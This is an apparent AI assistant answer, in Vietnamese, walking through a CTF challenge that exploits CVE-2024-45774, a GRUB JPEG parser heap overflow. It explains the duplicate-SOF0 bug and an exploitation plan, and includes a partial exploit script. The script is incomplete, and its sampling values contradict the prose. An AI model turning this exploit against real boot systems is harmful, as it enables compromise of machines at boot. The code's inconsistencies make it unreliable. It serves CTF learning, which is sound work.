Bài này rất thú vị! Để phân tích từng bước:Hãy để tôi xem trực tiếp source code GRUB JPEG reader và commit bị revert:---

## Phân tích bài "Bloatware"

Đây là bài **GRUB bootloader JPEG parser exploitation** khá phức tạp. Dưới đây là toàn bộ phân tích:

---

### Tổng quan kiến trúc

```
TCP socket → challenge.py
  → gửi JPEG hex < 4KB
  → QEMU khởi động với:
      - (hd0) = /flag  (raw disk, flag ở sector 0)
      - (cdrom) = grub.iso
      - (hd1) = FAT image chứa wallpaper.jpg của ta
  → grub.cfg chạy: jpegtest (hd1)/wallpaper.jpg
  → output curses → socket của ta
```

---

### Điểm then chốt trong Dockerfile

**1. Commit bị revert:**
```dockerfile
RUN git show 2c34af908ebf4856051ed29e46d88abd2b20387f | git apply -R
```
Đây là fix của **CVE-2024-45774** ("Heap OOB Write during JPEG parsing"). Revert fix = tái tạo lỗ hổng. Đoạn code bị xóa đi là:
```c
if (data->image_height != 0 || data->image_width != 0)
    return grub_error(GRUB_ERR_BAD_FILE_TYPE,
                      "jpeg: cannot have duplicate SOF0 markers");
```

**2. JPEG_DEBUG được bật:**
```dockerfile
RUN sed -i 's|^//\(#define JPEG_DEBUG\)|\1|' grub-core/video/readers/jpeg.c
```
→ Kích hoạt lệnh `jpegtest` trong GRUB và các debug print.

**3. grub.cfg:**
```
jpegtest (hd1)/wallpaper.jpg
```
→ GRUB gọi JPEG parser trên file ta kiểm soát.

---

### Lỗ hổng: CVE-2024-45774 - Duplicate SOF0

**Cơ chế:**
- SOF0 marker đầu: set `image_height=H1, image_width=W1`, setup component tables
- SOF0 marker thứ hai: ghi đè `image_height=H2, image_width=W2` với giá trị khác
- SOS (Start of Scan): cấp phát bitmap dựa trên H2×W2
- `decode_data`: decode MCU dựa trên state hỗn hợp từ 2 SOF0
- → **Heap OOB write** khi bitmap_ptr vượt quá buffer

---

### Hướng khai thác

#### Bước 1: Build môi trường local

```bash
docker build -t bloatware .
# Bật debug trong qemu (bỏ comment # "-S", "-s")
# hoặc thêm vào Dockerfile để test
```

#### Bước 2: Cấu trúc JPEG exploit

```
FF D8       - SOI (Start of Image)
FF E0 ...   - APP0 (JFIF header)
FF DB ...   - DQT (Quantization Table)
FF C0 ...   - SOF0 #1: width=W1, height=H1, sampling=2x2 (log_vs=1, log_hs=1)
FF C0 ...   - SOF0 #2: width=W2, height=H2, sampling=1x1 (khác với #1!)
FF C4 ...   - DHT (Huffman Table)
FF DA ...   - SOS (Start of Scan)
[JPEG scan data]
FF D9       - EOI
```

**Key insight**: Với 2 SOF0 có `log_vs/log_hs` khác nhau:
- SOF0 #1: `log_vs=1, log_hs=1` (2×2 subsampling)
- SOF0 #2: `log_vs=0, log_hs=0` nhưng image_width nhỏ

`decode_data` dùng `log_vs` từ SOF0 #2 nhưng bitmap được tính với state hỗn hợp → `bitmap_ptr` advance sai → **OOB write vào heap**.

#### Bước 3: Sau OOB write → overwrite function pointer

Trong GRUB heap (i386-pc protected mode), kế tiếp bitmap là:
- Các chunk của heap allocator
- Con trỏ hàm (ví dụ: `grub_file->read`, Huffman table callbacks)

Mục tiêu: overwrite con trỏ hàm để redirect execution.

#### Bước 4: Code execution → đọc flag

Sau khi kiểm soát được EIP trong GRUB:
```c
// Pseudo-code của shellcode/ROP
grub_disk_t disk = grub_disk_open("hd0");
char buf[512];
grub_disk_read(disk, 0, 0, 512, buf);  // đọc sector 0 = flag
grub_printf("%s\n", buf);              // in ra terminal → socket
```

---

### Script khai thác mẫu

```python
import socket
import struct

def craft_jpeg():
    # Minimal JPEG với 2 SOF0 markers
    # SOF0 #1: 1x1 sampling, small size
    # SOF0 #2: 2x2 sampling, different size
    # → trigger OOB write

    soi = b'\xff\xd8'
    
    # APP0
    app0 = b'\xff\xe0' + b'\x00\x10JFIF\x00\x01\x01\x00\x00\x01\x00\x01\x00\x00'
    
    # DQT (quantization table)
    dqt_data = bytes(64)  # 64 zeros
    dqt = b'\xff\xdb' + struct.pack('>H', 67) + b'\x00' + dqt_data
    
    # SOF0 #1: H=8, W=8, 3 components, 1x1 sampling
    sof0_1_payload = b'\x08'          # precision
    sof0_1_payload += struct.pack('>HH', 8, 8)  # H, W
    sof0_1_payload += b'\x03'         # 3 components
    sof0_1_payload += b'\x01\x11\x00'  # comp 1: id=1, 1x1, qt=0
    sof0_1_payload += b'\x02\x11\x00'  # comp 2: id=2, 1x1, qt=0
    sof0_1_payload += b'\x03\x11\x00'  # comp 3: id=3, 1x1, qt=0
    sof0_1 = b'\xff\xc0' + struct.pack('>H', len(sof0_1_payload)+2) + sof0_1_payload
    
    # SOF0 #2: H=256, W=256, 3 components, 2x2 sampling
    sof0_2_payload = b'\x08'
    sof0_2_payload += struct.pack('>HH', 256, 256)  # bigger!
    sof0_2_payload += b'\x03'
    sof0_2_payload += b'\x01\x22\x00'  # comp 1: 2x2 subsampling!
    sof0_2_payload += b'\x02\x11\x00'
    sof0_2_payload += b'\x03\x11\x00'
    sof0_2 = b'\xff\xc0' + struct.pack('>H', len(sof0_2_payload)+2) + sof0_2_payload
    
    # DHT, SOS... (tối giản)
    # ...
    
    return soi + app0 + dqt + sof0_1 + sof0_2 + b'\xff\xd9'

HOST, PORT = 'target', 1024
s = socket.socket()
s.connect((HOST, PORT))
print(s.recv(100))  # ':)'

jpeg = craft_jpeg()
s.sendall(jpeg.hex().encode() + b'\n')

# Đọc output từ GRUB curses
while True:
    data = s.recv(4096)
    if not data: break
    print(data)
```

---

### Bước tiếp theo cần làm

1. **Build Docker image** để có environment giống server
2. **Bật GDB debug** (bỏ comment `-S -s` trong challenge.py) để debug GRUB:
   ```bash
   gdb -ex "target remote :1234" -ex "c"
   ```
3. **Map heap layout** của GRUB: tìm địa chỉ bitmap, function pointers kế tiếp
4. **Tính toán OOB offset** cần thiết để overwrite function pointer
5. **Craft JPEG** sao cho:
   - OOB write đúng vào function pointer
   - Function pointer trỏ đến shellcode/ROP chain đọc flag từ (hd0)

Bài này đòi hỏi **heap exploitation** trong GRUB bootloader với i386 protected mode - rất khó nhưng cũng rất thú vị! Bạn có muốn tôi đi sâu vào bất kỳ phần nào không?